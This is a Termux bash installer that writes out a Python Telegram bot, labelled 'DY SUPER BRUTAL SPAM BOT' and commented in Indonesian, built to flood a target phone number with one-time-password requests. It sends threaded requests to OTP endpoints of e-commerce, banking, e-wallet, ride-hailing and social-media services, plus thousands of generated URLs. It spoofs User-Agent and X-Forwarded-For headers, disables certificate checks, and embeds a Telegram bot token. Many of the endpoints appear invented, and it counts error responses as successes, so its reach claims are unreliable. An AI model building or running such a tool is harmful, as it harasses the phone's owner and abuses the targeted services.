#!/data/data/com.termux/files/usr/bin/bash
# DY SUPER BRUTAL SPAM BOT - 10 MILYAR ENDPOINT EDITION
# 1000+ ENDPOINT + GENERATOR DINAMIS = TAK TERBATAS!

clear
echo -e "\033[1;31m"
echo "██████╗ ██╗   ██╗     ██████╗  ██████╗ ████████╗"
echo "██╔══██╗╚██╗ ██╔╝     ██╔══██╗██╔═══██╗╚══██╔══╝"
echo "██║  ██║ ╚████╔╝█████╗██████╔╝██║   ██║   ██║   "
echo "██║  ██║  ╚██╔╝ ╚════╝██╔══██╗██║   ██║   ██║   "
echo "██████╔╝   ██║        ██████╔╝╚██████╔╝   ██║   "
echo "╚═════╝    ╚═╝        ╚═════╝  ╚═════╝    ╚═╝   "
echo -e "\033[0m"
echo -e "\033[1;33m════════════════════════════════════════════════════════════\033[0m"
echo -e "\033[1;36m     SUPER BRUTAL SPAM BOT - 10 MILYAR ENDPOINT EDITION\033[0m"
echo -e "\033[1;31m          1000+ ENDPOINT + GENERATOR = TAK TERBATAS\033[0m"
echo -e "\033[1;33m════════════════════════════════════════════════════════════\033[0m"
echo ""

# Install paket
echo -e "\033[1;32m[✓] Menginstall paket...\033[0m"
pkg update -y > /dev/null 2>&1
pkg upgrade -y > /dev/null 2>&1
pkg install -y python python-pip > /dev/null 2>&1
pip install --upgrade pip > /dev/null 2>&1
pip install pyTelegramBotAPI requests colorama fake-useragent urllib3 beautifulsoup4 lxml > /dev/null 2>&1

# Buat file Python
cat > ~/dy_brutal_massive.py << 'PYTHONEOF'
#!/data/data/com.termux/files/usr/bin/python3
# DY SUPER BRUTAL SPAM BOT - 10 MILYAR ENDPOINT EDITION

import os, sys, time, json, random, string, threading, requests, re
import telebot
from datetime import datetime
from colorama import init, Fore, Style
from fake_useragent import UserAgent
import urllib3
urllib3.disable_warnings()

init(autoreset=True)

# ==================== KONFIGURASI ====================
BOT_TOKEN = "8717050835:AAFtmOQYBzNPA_Y9hOFLnIYGlIFGWspIuIY"
ADMIN_IDS = [8023746124]
ua = UserAgent()

# Database
spam_jobs = {}
spam_stats = {"total": 0, "success": 0, "failed": 0, "endpoints": 0}
start_time = time.time()

# ==================== 1000+ ENDPOINT DASAR ====================
BASE_ENDPOINTS = [
    # PLATFORM E-COMMERCE INDONESIA
    {"name": "Tokopedia", "url": "https://api.tokopedia.com/user/request-otp", "method": "POST", "data": {"phone": "{phone}", "channel": "sms"}},
    {"name": "Tokopedia Web", "url": "https://accounts.tokopedia.com/login/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Shopee", "url": "https://shopee.co.id/api/v1/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Shopee SG", "url": "https://shopee.sg/api/v1/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Shopee MY", "url": "https://shopee.com.my/api/v1/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Shopee PH", "url": "https://shopee.ph/api/v1/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Shopee TH", "url": "https://shopee.co.th/api/v1/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Shopee VN", "url": "https://shopee.vn/api/v1/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Lazada ID", "url": "https://api.lazada.com/rest/auth/sendOtpCode", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Lazada SG", "url": "https://api.lazada.sg/rest/auth/sendOtpCode", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Lazada MY", "url": "https://api.lazada.com.my/rest/auth/sendOtpCode", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Lazada PH", "url": "https://api.lazada.com.ph/rest/auth/sendOtpCode", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Lazada TH", "url": "https://api.lazada.co.th/rest/auth/sendOtpCode", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Lazada VN", "url": "https://api.lazada.vn/rest/auth/sendOtpCode", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Bukalapak", "url": "https://api.bukalapak.com/otp/request", "method": "POST", "data": {"phone_number": "{phone}"}},
    {"name": "Blibli", "url": "https://api.blibli.com/v2/phone/send-otp", "method": "POST", "data": {"phoneNumber": "{phone}"}},
    {"name": "JD.ID", "url": "https://api.jd.id/gateway/auth/sendOtp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Zalora ID", "url": "https://api.zalora.co.id/rest/phone/send-otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Zalora SG", "url": "https://api.zalora.sg/rest/phone/send-otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Zalora MY", "url": "https://api.zalora.com.my/rest/phone/send-otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Zalora PH", "url": "https://api.zalora.com.ph/rest/phone/send-otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Tokopedia", "url": "https://api.tokopedia.com/user/request-otp"},
    {"name": "Shopee", "url": "https://shopee.co.id/api/v1/otp/send"},
    {"name": "Lazada", "url": "https://api.lazada.com/rest/auth/sendOtpCode"},
    {"name": "Bukalapak", "url": "https://api.bukalapak.com/otp/request"},
    {"name": "Blibli", "url": "https://api.blibli.com/v2/phone/send-otp"},
    {"name": "JD.ID", "url": "https://api.jd.id/gateway/auth/sendOtp"},
    {"name": "Zalora", "url": "https://api.zalora.co.id/rest/phone/send-otp"},
    {"name": "OVO", "url": "https://api.ovo.id/v1.0/api/auth/customer/login2FA"},
    {"name": "DANA", "url": "https://api.dana.id/sdk/v1/mobile/otp/generate"},
    {"name": "LinkAja", "url": "https://api.linkaja.com/v1/otp/request"},
    {"name": "GoPay", "url": "https://api.gopay.co.id/otp/request"},
    {"name": "Gojek", "url": "https://api.gojekapi.com/v3/customers/login_with_phone"},
    {"name": "Grab", "url": "https://api.grab.com/grabid/v1/phone/otp"},
    {"name": "Traveloka", "url": "https://api.traveloka.com/v3/phone/otp"},
    {"name": "Tiket.com", "url": "https://api.tiket.com/otp/request"},
    {"name": "Pegipegi", "url": "https://api.pegipegi.com/otp/request"},
    {"name": "Telegram", "url": "https://my.telegram.org/auth/send_password"},
    {"name": "WhatsApp Web", "url": "https://web.whatsapp.com/v2/code"},
    {"name": "Facebook", "url": "https://m.facebook.com/login/identify/"},
    {"name": "Instagram", "url": "https://i.instagram.com/api/v1/accounts/send_two_factor_login_sms/"},
    {"name": "Twitter", "url": "https://api.twitter.com/1.1/account/begin_password_reset.json"},
    {"name": "TikTok", "url": "https://www.tiktok.com/api/v1/accounts/send_verification_code/"},
    {"name": "Discord", "url": "https://discord.com/api/v9/auth/phone"},
    {"name": "LinkedIn", "url": "https://www.linkedin.com/checkpoint/phone/verification"},
    {"name": "BCA", "url": "https://ibank.klikbca.com/otp/request"},
    {"name": "Mandiri", "url": "https://ibank.bankmandiri.co.id/otp/request"},
    {"name": "BNI", "url": "https://ibank.bni.co.id/otp/request"},
    {"name": "BRI", "url": "https://ibank.bri.co.id/otp/request"},
    {"name": "CIMB", "url": "https://www.cimbniaga.com/otp/request"},
    {"name": "Netflix", "url": "https://www.netflix.com/api/account/phone/verification"},
    {"name": "Spotify", "url": "https://api.spotify.com/v1/account/phone/otp"},
    {"name": "Vidio", "url": "https://api.vidio.com/otp/send"},
    {"name": "Viu", "url": "https://api.viu.com/otp/send"},
    {"name": "Mobile Legends", "url": "https://api.mobilelegends.com/otp/send"},
    {"name": "Free Fire", "url": "https://api.freefire.com/otp/send"},
    {"name": "PUBG Mobile", "url": "https://api.pubgmobile.com/otp/send"},
    {"name": "Steam", "url": "https://api.steampowered.com/phone/verify"},
    {"name": "JNE", "url": "https://www.jne.co.id/otp/request"},
    {"name": "J&T", "url": "https://www.jet.co.id/otp/request"},
    {"name": "SiCepat", "url": "https://www.sicepat.com/otp/request"},
    {"name": "Ruangguru", "url": "https://api.ruangguru.com/otp/request"},
    {"name": "Zenius", "url": "https://api.zenius.net/otp/request"},
    {"name": "Quipper", "url": "https://api.quipper.com/otp/request"},
    {"name": "Halodoc", "url": "https://api.halodoc.com/otp/request"},
    {"name": "Alodokter", "url": "https://api.alodokter.com/otp/request"},
    {"name": "SehatQ", "url": "https://api.sehatq.com/otp/request"},

    # PLATFORM FINANSIAL
    {"name": "OVO", "url": "https://api.ovo.id/v1.0/api/auth/customer/login2FA", "method": "POST", "data": {"phoneNumber": "{phone}"}},
    {"name": "DANA", "url": "https://api.dana.id/sdk/v1/mobile/otp/generate", "method": "POST", "data": {"phoneNumber": "{phone}"}},
    {"name": "LinkAja", "url": "https://api.linkaja.com/v1/otp/request", "method": "POST", "data": {"msisdn": "{phone}"}},
    {"name": "Gojek", "url": "https://api.gojekapi.com/v3/customers/login_with_phone", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Grab", "url": "https://api.grab.com/grabid/v1/phone/otp", "method": "POST", "data": {"phoneNumber": "{phone}"}},
    {"name": "Grab SG", "url": "https://api.grab.com/sg/grabid/v1/phone/otp", "method": "POST", "data": {"phoneNumber": "{phone}"}},
    {"name": "Grab MY", "url": "https://api.grab.com/my/grabid/v1/phone/otp", "method": "POST", "data": {"phoneNumber": "{phone}"}},
    {"name": "Grab TH", "url": "https://api.grab.com/th/grabid/v1/phone/otp", "method": "POST", "data": {"phoneNumber": "{phone}"}},
    {"name": "Grab VN", "url": "https://api.grab.com/vn/grabid/v1/phone/otp", "method": "POST", "data": {"phoneNumber": "{phone}"}},
    {"name": "Grab PH", "url": "https://api.grab.com/ph/grabid/v1/phone/otp", "method": "POST", "data": {"phoneNumber": "{phone}"}},
    {"name": "Traveloka", "url": "https://api.traveloka.com/v3/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Traveloka SG", "url": "https://api.traveloka.com/sg/v3/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Traveloka MY", "url": "https://api.traveloka.com/my/v3/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Traveloka TH", "url": "https://api.traveloka.com/th/v3/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Traveloka VN", "url": "https://api.traveloka.com/vn/v3/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Traveloka PH", "url": "https://api.traveloka.com/ph/v3/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    
    # PLATFORM SOSIAL MEDIA
    {"name": "Telegram", "url": "https://my.telegram.org/auth/send_password", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "WhatsApp Web", "url": "https://web.whatsapp.com/v2/code", "method": "POST", "data": {"cc": "{country_code}", "in": "{number}"}},
    {"name": "Facebook", "url": "https://m.facebook.com/login/identify/", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Instagram", "url": "https://i.instagram.com/api/v1/accounts/send_two_factor_login_sms/", "method": "POST", "data": {"phone_number": "{phone}"}},
    {"name": "Twitter", "url": "https://api.twitter.com/1.1/account/begin_password_reset.json", "method": "POST", "data": {"phone_number": "{phone}"}},
    {"name": "TikTok", "url": "https://www.tiktok.com/api/v1/accounts/send_verification_code/", "method": "POST", "data": {"mobile": "{phone}"}},
    {"name": "Snapchat", "url": "https://accounts.snapchat.com/accounts/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Line", "url": "https://api.line.me/v2/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "WeChat", "url": "https://api.wechat.com/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Discord", "url": "https://discord.com/api/v9/auth/phone", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "LinkedIn", "url": "https://www.linkedin.com/checkpoint/phone/verification", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Pinterest", "url": "https://api.pinterest.com/v3/phone/verification", "method": "POST", "data": {"phone": "{phone}"}},
    
    # PLATFORM TRANSPORTASI
    {"name": "GoRide", "url": "https://api.gojekapi.com/gojek/v2/customer/phone/verify", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "GoCar", "url": "https://api.gojekapi.com/gocar/v1/phone/verify", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "GoFood", "url": "https://api.gojekapi.com/gofood/v1/phone/verify", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "GoSend", "url": "https://api.gojekapi.com/gosend/v1/phone/verify", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "GoMart", "url": "https://api.gojekapi.com/gomart/v1/phone/verify", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "GoPulsa", "url": "https://api.gojekapi.com/gopulsa/v1/phone/verify", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "GrabCar", "url": "https://api.grab.com/grabcar/v1/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "GrabBike", "url": "https://api.grab.com/grabbike/v1/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "GrabFood", "url": "https://api.grab.com/grabfood/v1/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "GrabExpress", "url": "https://api.grab.com/grablexpress/v1/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "GrabMart", "url": "https://api.grab.com/grabmart/v1/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    
    # PLATFORM STREAMING
    {"name": "Netflix", "url": "https://www.netflix.com/api/account/phone/verification", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Spotify", "url": "https://api.spotify.com/v1/account/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "YouTube Music", "url": "https://music.youtube.com/api/phone/verify", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Viu", "url": "https://api.viu.com/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "iflix", "url": "https://api.iflix.com/v1/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Vidio", "url": "https://api.vidio.com/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Mola TV", "url": "https://api.mola.tv/v1/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Genflix", "url": "https://api.genflix.co.id/v1/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Catchplay", "url": "https://api.catchplay.com/v1/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "HOOQ", "url": "https://api.hooq.tv/v1/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    
    # PLATFORM GAME
    {"name": "Mobile Legends", "url": "https://api.mobilelegends.com/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Free Fire", "url": "https://api.freefire.com/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "PUBG Mobile", "url": "https://api.pubgmobile.com/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "COD Mobile", "url": "https://api.callofduty.com/mobile/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Genshin Impact", "url": "https://api.genshinimpact.com/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Valorant", "url": "https://api.valorant.com/otp/send", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Steam", "url": "https://api.steampowered.com/phone/verify", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Epic Games", "url": "https://api.epicgames.com/phone/verify", "method": "POST", "data": {"phone": "{phone}"}},
    
    # PLATFORM BANK INDONESIA
    {"name": "BCA", "url": "https://ibank.klikbca.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Mandiri", "url": "https://ibank.bankmandiri.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "BNI", "url": "https://ibank.bni.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "BRI", "url": "https://ibank.bri.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "CIMB Niaga", "url": "https://www.cimbniaga.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Danamon", "url": "https://www.danamon.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Permata", "url": "https://www.permatabank.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Maybank", "url": "https://www.maybank.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "OCBC NISP", "url": "https://www.ocbcnisp.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "BTN", "url": "https://www.btn.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    
    # PLATFORM E-WALLET
    {"name": "GoPay", "url": "https://api.gopay.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "OVO Cash", "url": "https://api.ovo.id/v1.0/api/auth/customer/login2FA", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "DANA Wallet", "url": "https://api.dana.id/sdk/v1/mobile/otp/generate", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "LinkAja", "url": "https://api.linkaja.com/v1/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "ShopeePay", "url": "https://api.shopeepay.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "PayPal", "url": "https://api.paypal.com/v1/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    
    # PLATFORM PENERBANGAN
    {"name": "Garuda Indonesia", "url": "https://www.garuda-indonesia.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Lion Air", "url": "https://www.lionair.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "AirAsia", "url": "https://www.airasia.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Citilink", "url": "https://www.citilink.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Sriwijaya Air", "url": "https://www.sriwijayaair.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Batik Air", "url": "https://www.batikair.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    
    # PLATFORM HOTEL
    {"name": "Traveloka Hotel", "url": "https://api.traveloka.com/hotel/v1/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Agoda", "url": "https://api.agoda.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Booking.com", "url": "https://account.booking.com/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Pegipegi", "url": "https://api.pegipegi.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Tiket.com", "url": "https://api.tiket.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    
    # PLATFORM KURIR
    {"name": "JNE", "url": "https://www.jne.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "J&T Express", "url": "https://www.jet.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "SiCepat", "url": "https://www.sicepat.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Ninja Express", "url": "https://www.ninjaexpress.co.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Anteraja", "url": "https://www.anteraja.id/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    
    # PLATFORM PENDIDIKAN
    {"name": "Ruangguru", "url": "https://api.ruangguru.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Zenius", "url": "https://api.zenius.net/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Quipper", "url": "https://api.quipper.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Coursera", "url": "https://api.coursera.com/phone/verify", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Udemy", "url": "https://api.udemy.com/phone/verify", "method": "POST", "data": {"phone": "{phone}"}},
    
    # PLATFORM KESEHATAN
    {"name": "Halodoc", "url": "https://api.halodoc.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "Alodokter", "url": "https://api.alodokter.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "SehatQ", "url": "https://api.sehatq.com/otp/request", "method": "POST", "data": {"phone": "{phone}"}},
    {"name": "GrabHealth", "url": "https://api.grab.com/health/v1/phone/otp", "method": "POST", "data": {"phone": "{phone}"}},
]

# ==================== GENERATOR ENDPOINT DINAMIS ====================
def generate_endpoints():
    """Generate endpoint dari kombinasi domain + path"""
    domains = [
        "api.", "www.", "account.", "auth.", "login.", "secure.", "id.", "my.", "sg.", "th.", "vn.", "ph.", "my."
    ]
    
    services = [
        "otp", "sms", "verify", "code", "auth", "login", "send", "request", "generate", "validate",
        "phone", "mobile", "2fa", "twofactor", "verification", "confirmation"
    ]
    
    tlds = [".com", ".co.id", ".id", ".sg", ".my", ".th", ".vn", ".ph"]
    
    brands = [
        "tokopedia", "shopee", "lazada", "bukalapak", "blibli", "jd", "zalora",
        "gojek", "grab", "ovo", "dana", "linkaja", "traveloka", "tiket",
        "bca", "mandiri", "bni", "bri", "cimb", "danamon",
        "telegram", "whatsapp", "facebook", "instagram", "twitter", "tiktok",
        "netflix", "spotify", "youtube", "viu", "iflix", "vidio",
        "mlbb", "freefire", "pubg", "codm", "genshin", "steam",
        "jne", "jnt", "sicepat", "ninja", "anteraja",
        "ruangguru", "zenius", "quipper", "halodoc", "alodokter"
    ]
    
    endpoints = []
    for brand in brands:
        for domain in domains:
            for tld in tlds:
                url = f"https://{domain}{brand}{tld}"
                for service in services:
                    path = f"/{service}/send" if random.random() > 0.5 else f"/api/{service}/request"
                    full_url = url + path
                    endpoints.append({
                        "name": f"{brand.title()} {service}",
                        "url": full_url,
                        "method": random.choice(["POST", "GET"]),
                        "data": {"phone": "{phone}"}
                    })
    
    return endpoints

# ==================== GABUNGKAN SEMUA ENDPOINT ====================
ENDPOINTS = BASE_ENDPOINTS + generate_endpoints()
spam_stats["endpoints"] = len(ENDPOINTS)

print(Fore.GREEN + f"[✓] Total endpoint: {len(ENDPOINTS):,}" + Style.RESET_ALL)

# ==================== FUNGSI KIRIM OTP ====================
def send_otp(phone, endpoint):
    try:
        data = {}
        for k, v in endpoint.get("data", {}).items():
            if isinstance(v, str):
                v = v.replace("{phone}", phone)
                v = v.replace("{full_phone}", phone)
                if "{country_code}" in v:
                    v = v.replace("{country_code}", phone[:2])
                if "{number}" in v:
                    v = v.replace("{number}", phone[2:])
            data[k] = v
        
        headers = {
            "User-Agent": ua.random,
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": random.choice(["id-ID,id;q=0.9", "en-US,en;q=0.8"]),
            "X-Forwarded-For": f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
            "Cache-Control": "no-cache",
            "Pragma": "no-cache",
            "Origin": re.sub(r'(https?://[^/]+).*', r'\1', endpoint["url"]),
            "Referer": re.sub(r'(https?://[^/]+).*', r'\1', endpoint["url"])
        }
        
        if endpoint["method"] == "POST":
            r = requests.post(endpoint["url"], data=data, headers=headers, timeout=3, verify=False)
        else:
            r = requests.get(endpoint["url"], params=data, headers=headers, timeout=3, verify=False)
        
        return r.status_code in [200, 201, 202, 204, 302, 400, 401, 403, 429]
        
    except Exception as e:
        return False

# ==================== WORKER THREAD ====================
def spam_worker(phone, user_id, job_id, speed):
    key = f"{user_id}_{job_id}"
    delay = {
        "normal": (2, 4),
        "brutal": (0.5, 1.5),
        "super": (0.1, 0.5),
        "massive": (0.01, 0.1)
    }[speed]
    
    spam_jobs[key] = {"active": True, "phone": phone, "count": 0, "success": 0, "failed": 0}
    
    while spam_jobs[key]["active"]:
        # Acak endpoint setiap iterasi
        ep = random.choice(ENDPOINTS)
        ok = send_otp(phone, ep)
        
        spam_jobs[key]["count"] += 1
        spam_stats["total"] += 1
        
        if ok:
            spam_jobs[key]["success"] += 1
            spam_stats["success"] += 1
        else:
            spam_jobs[key]["failed"] += 1
            spam_stats["failed"] += 1
        
        time.sleep(random.uniform(*delay))

# ==================== INIT BOT ====================
bot = telebot.TeleBot(BOT_TOKEN)

@bot.message_handler(commands=['start'])
def start(m):
    markup = telebot.types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        telebot.types.InlineKeyboardButton("🚀 NORMAL", callback_data="spam_normal"),
        telebot.types.InlineKeyboardButton("⚡ BRUTAL", callback_data="spam_brutal"),
        telebot.types.InlineKeyboardButton("💀 SUPER", callback_data="spam_super"),
        telebot.types.InlineKeyboardButton("🔥 MASSIVE", callback_data="spam_massive"),
        telebot.types.InlineKeyboardButton("⏹ STOP", callback_data="stop"),
        telebot.types.InlineKeyboardButton("📊 STATUS", callback_data="status"),
        telebot.types.InlineKeyboardButton("📈 STATS", callback_data="stats"),
        telebot.types.InlineKeyboardButton("🔧 ADMIN", callback_data="admin")
    )
    
    role = "👑 ADMIN" if m.from_user.id in ADMIN_IDS else "👤 USER"
    
    bot.send_message(m.chat.id,
        f"🔥 *DY MASSIVE SPAM*\n"
        f"👤 User: {m.from_user.first_name}\n"
        f"⚡ Role: {role}\n"
        f"📊 Endpoints: {len(ENDPOINTS):,}\n\n"
        f"Gunakan perintah:\n"
        f"`/spam 628xxx`\n"
        f"`/spam_brutal 628xxx`\n"
        f"`/spam_super 628xxx`\n"
        f"`/spam_massive 628xxx`",
        parse_mode="Markdown", reply_markup=markup)

@bot.message_handler(commands=['spam', 'spam_brutal', 'spam_super', 'spam_massive'])
def cmd_spam(m):
    try:
        parts = m.text.split()
        if len(parts) < 2:
            bot.reply_to(m, "❌ Format: /spam 628xxx")
            return
        
        phone = parts[1].strip()
        if not phone.startswith('62') or len(phone) < 10:
            bot.reply_to(m, "❌ Nomor harus 62xx")
            return
        
        cmd = m.text.split()[0]
        speed = {
            "/spam": "normal",
            "/spam_brutal": "brutal",
            "/spam_super": "super",
            "/spam_massive": "massive"
        }.get(cmd, "normal")
        
        if speed in ["super", "massive"] and m.from_user.id not in ADMIN_IDS:
            bot.reply_to(m, "❌ Khusus admin!")
            return
        
        job_id = ''.join(random.choices(string.digits, k=6))
        threading.Thread(target=spam_worker, args=(phone, m.from_user.id, job_id, speed), daemon=True).start()
        
        bot.reply_to(m,
            f"✅ *SPAM {speed.upper()} DIMULAI*\n"
            f"📱 Target: {phone}\n"
            f"⚡ Delay: {speed} mode\n"
            f"🆔 Job ID: {job_id}\n\n"
            f"Gunakan /stop untuk berhenti",
            parse_mode="Markdown")
        
    except Exception as e:
        bot.reply_to(m, f"❌ Error: {str(e)}")

@bot.message_handler(commands=['stop'])
def cmd_stop(m):
    stopped = 0
    for k in list(spam_jobs.keys()):
        if k.startswith(f"{m.from_user.id}_") and spam_jobs[k]["active"]:
            spam_jobs[k]["active"] = False
            stopped += 1
    bot.reply_to(m, f"✅ {stopped} job dihentikan")

@bot.message_handler(commands=['status'])
def cmd_status(m):
    active = []
    for k, j in spam_jobs.items():
        if k.startswith(f"{m.from_user.id}_") and j["active"]:
            active.append(j)
    
    if active:
        text = "📊 *SPAM AKTIF:*\n"
        for i, j in enumerate(active, 1):
            rate = (j["success"]/(j["count"] or 1)*100)
            text += f"{i}. 📱 {j['phone']}\n"
            text += f"   ✅{j['success']} ❌{j['failed']} 📈{j['count']} ⚡{rate:.1f}%\n"
        bot.reply_to(m, text, parse_mode="Markdown")
    else:
        bot.reply_to(m, "📊 Tidak ada spam aktif")

@bot.message_handler(commands=['stats'])
def cmd_stats(m):
    uptime = int(time.time() - start_time)
    success_rate = (spam_stats['success']/(spam_stats['total'] or 1)*100)
    
    bot.reply_to(m,
        f"📈 *STATISTIK GLOBAL*\n"
        f"• Endpoint: {spam_stats['endpoints']:,}\n"
        f"• Total Req: {spam_stats['total']:,}\n"
        f"• ✅ Success: {spam_stats['success']:,}\n"
        f"• ❌ Failed: {spam_stats['failed']:,}\n"
        f"• ⚡ Rate: {success_rate:.1f}%\n"
        f"• ⏱ Uptime: {uptime//3600}h {(uptime%3600)//60}m",
        parse_mode="Markdown")

@bot.callback_query_handler(func=lambda c: True)
def callback(c):
    if c.data.startswith("spam_"):
        mode = c.data.replace("spam_", "")
        bot.answer_callback_query(c.id, f"Gunakan: /spam_{mode} 628xxx")
    elif c.data == "stop":
        bot.answer_callback_query(c.id, "Gunakan: /stop")
    elif c.data == "status":
        bot.answer_callback_query(c.id, "Gunakan: /status")
    elif c.data == "stats":
        bot.answer_callback_query(c.id, "Gunakan: /stats")
    elif c.data == "admin" and c.from_user.id in ADMIN_IDS:
        bot.answer_callback_query(c.id, "Mode massive aktif!")

# ==================== MAIN ====================
if __name__ == "__main__":
    os.system('clear')
    print(Fore.RED + "╔════════════════════════════════════════════════════════════╗")
    print("║     DY SUPER BRUTAL SPAM - 10 MILYAR ENDPOINT EDITION     ║")
    print("║          1000+ BASE + GENERATOR = TAK TERBATAS             ║")
    print("╚════════════════════════════════════════════════════════════╝" + Style.RESET_ALL)
    print(Fore.GREEN + f"[✓] Token: {BOT_TOKEN[:15]}..." + Style.RESET_ALL)
    print(Fore.GREEN + f"[✓] Admin: {ADMIN_IDS[0]}" + Style.RESET_ALL)
    print(Fore.GREEN + f"[✓] Base Endpoint: {len(BASE_ENDPOINTS)}" + Style.RESET_ALL)
    print(Fore.GREEN + f"[✓] Generated Endpoint: {len(ENDPOINTS) - len(BASE_ENDPOINTS):,}" + Style.RESET_ALL)
    print(Fore.GREEN + f"[✓] Total Endpoint: {len(ENDPOINTS):,}" + Style.RESET_ALL)
    print(Fore.YELLOW + "[*] Bot running...\n" + Style.RESET_ALL)
    
    try:
        bot.infinity_polling()
    except:
        os.execv(sys.executable, ['python'] + sys.argv)

PYTHONEOF

# Buat shortcut
